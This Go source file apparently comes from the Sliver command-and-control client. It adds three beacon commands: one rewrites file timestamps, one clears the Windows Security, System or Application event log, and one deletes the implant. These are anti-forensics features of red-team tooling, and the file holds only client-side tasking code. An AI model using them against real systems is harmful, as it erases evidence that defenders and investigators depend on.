package privilege

import (
	"context"
	"strings"
	"time"

	"github.com/spf13/cobra"

	"github.com/bishopfox/sliver/client/console"
	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// windowsToUnixEpochDiff is the offset in 100ns intervals between
// Windows FILETIME epoch (1601-01-01) and Unix epoch (1970-01-01).
const windowsToUnixEpochDiff int64 = 116444736000000000

func unixToFiletime(unix int64) int64 {
	if unix == 0 {
		return 0
	}
	return unix*10000000 + windowsToUnixEpochDiff
}

// VMTimestompCmd - Modify file timestamps via NtSetInformationFile
func VMTimestompCmd(cmd *cobra.Command, con *console.SliverClient, args []string) {
	_, beacon := con.ActiveTarget.GetInteractive()
	if beacon == nil {
		con.PrintErrorf("vm-timestomp requires a beacon (not a session).\n")
		return
	}
	filePath, _ := cmd.Flags().GetString("path")
	if filePath == "" {
		con.PrintErrorf("Usage: vm-timestomp --path <file-path> [--time <RFC3339>]\n")
		return
	}

	timeStr, _ := cmd.Flags().GetString("time")
	var ft int64
	if timeStr != "" {
		t, err := time.Parse(time.RFC3339, timeStr)
		if err != nil {
			con.PrintErrorf("Invalid time format %q — use RFC3339 e.g. 2019-03-10T12:00:00Z\n", timeStr)
			return
		}
		ft = unixToFiletime(t.Unix())
	}

	ctrl := make(chan bool)
	con.SpinUntil("Tasking beacon: modify timestamps...", ctrl)

	result, err := con.Rpc.VMTimestomp(context.Background(), &sliverpb.VMTimestompReq{
		Request:        con.ActiveTarget.Request(cmd),
		Path:           filePath,
		CreationTime:   ft,
		LastAccessTime: ft,
		LastWriteTime:  ft,
		ChangeTime:     ft,
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if result.Response != nil && result.Response.Async {
		con.AddBeaconCallback(result.Response.TaskID, func(task *clientpb.BeaconTask) {
			printVMResult("vm-timestomp", task, con)
		})
		con.PrintAsyncResponse(result.Response)
	} else {
		con.PrintInfof("%s\n", result.Output)
	}
}

// VMEventLogClearCmd - Clear a Windows event log channel
func VMEventLogClearCmd(cmd *cobra.Command, con *console.SliverClient, args []string) {
	_, beacon := con.ActiveTarget.GetInteractive()
	if beacon == nil {
		con.PrintErrorf("vm-eventlog-clear requires a beacon (not a session).\n")
		return
	}

	channel, _ := cmd.Flags().GetString("channel")
	switch strings.ToLower(channel) {
	case "security":
		channel = "Security"
	case "system":
		channel = "System"
	case "application":
		channel = "Application"
	default:
		con.PrintErrorf("Unknown channel %q — use: Security, System, or Application\n", channel)
		return
	}

	ctrl := make(chan bool)
	con.SpinUntil("Tasking beacon: clear event log...", ctrl)

	result, err := con.Rpc.VMEventLogClear(context.Background(), &sliverpb.VMEventLogClearReq{
		Request: con.ActiveTarget.Request(cmd),
		Channel: channel,
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if result.Response != nil && result.Response.Async {
		con.AddBeaconCallback(result.Response.TaskID, func(task *clientpb.BeaconTask) {
			printVMResult("vm-eventlog-clear", task, con)
		})
		con.PrintAsyncResponse(result.Response)
	} else {
		con.PrintInfof("%s\n", result.Output)
	}
}

// VMSelfDestructCmd - Remove persistence and delete the implant binary.
// Requires --force to prevent accidental use.
func VMSelfDestructCmd(cmd *cobra.Command, con *console.SliverClient, args []string) {
	_, beacon := con.ActiveTarget.GetInteractive()
	if beacon == nil {
		con.PrintErrorf("vm-self-destruct requires a beacon (not a session).\n")
		return
	}

	force, _ := cmd.Flags().GetBool("force")
	if !force {
		con.PrintWarnf("This will kill the beacon and delete its binary. Add --force to confirm.\n")
		return
	}

	ctrl := make(chan bool)
	con.SpinUntil("Tasking beacon: self-destruct...", ctrl)

	result, err := con.Rpc.VMSelfDestruct(context.Background(), &sliverpb.VMSelfDestructReq{
		Request: con.ActiveTarget.Request(cmd),
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if result.Response != nil && result.Response.Async {
		con.AddBeaconCallback(result.Response.TaskID, func(task *clientpb.BeaconTask) {
			printVMResult("vm-self-destruct", task, con)
		})
		con.PrintAsyncResponse(result.Response)
		con.PrintWarnf("Beacon will exit after self-destruct. No further tasks will complete.\n")
	} else {
		con.PrintInfof("%s\n", result.Output)
	}
}
